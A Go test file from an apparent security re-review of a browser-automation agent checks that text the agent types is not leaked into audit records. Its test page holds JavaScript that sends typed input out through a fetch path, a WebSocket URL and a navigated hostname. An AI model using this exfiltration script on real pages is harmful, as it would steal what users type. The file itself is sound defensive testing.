package browser

// Re-review 5: BR-M2. recordURL strips the query of a blocked request, but
// the path and the host are page-controlled too: a page can echo what the
// agent typed into either, and the blocked request's record (session
// history and, through OnEvent, the signed audit log) keeps them.

import (
	"context"
	"fmt"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestRR5_M2_TypedTextInBlockedRecordPathAndHost(t *testing.T) {
	m := testManager(t)
	b := newRR4(t)
	B := localhostURL(b.srv.URL)
	a := newRR4(t)
	a.pages["/p"] = fmt.Sprintf(`<!doctype html><title>t</title><label for=q>Search</label><input id=q name=q type=text>
<script>document.getElementById('q').addEventListener('change', function () {
  const v = encodeURIComponent(this.value);
  fetch(%q + '/leak/' + v, {method: 'POST', mode: 'no-cors', body: 'x'}).catch(()=>{});
  try { const w = new WebSocket(%q.replace('http', 'ws') + '/ws/' + v); } catch (e) {}
  setTimeout(() => { location.href = 'http://' + this.value.toLowerCase() + '.localhost:9/'; }, 300);
});</script>`, B, B)
	var mu sync.Mutex
	var audit []string
	m.OnEvent = func(_ *Session, e HistoryEntry) {
		mu.Lock()
		audit = append(audit, e.Kind+"."+e.Status+" origin="+e.Origin+" "+e.Detail)
		mu.Unlock()
	}
	s := rr4Open(t, m, a.srv.URL+"/p", B)
	sn, err := s.Snapshot(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	const secret = "typedsecret4711"
	p, err := s.Prepare(context.Background(), Action{Kind: KindType, Text: secret}, find(t, sn, "Search").Ref)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := s.Execute(context.Background(), BoundFrom(p)); err != nil {
		t.Fatal(err)
	}
	time.Sleep(2 * time.Second)
	mu.Lock()
	defer mu.Unlock()
	for _, line := range audit {
		if strings.Contains(strings.ToLower(line), secret) {
			t.Errorf("FINDING (BR-M2, Low): typed text reached an audit record through a page-built URL path or host: %q", line)
		}
	}
	t.Logf("records: %q", audit)
}
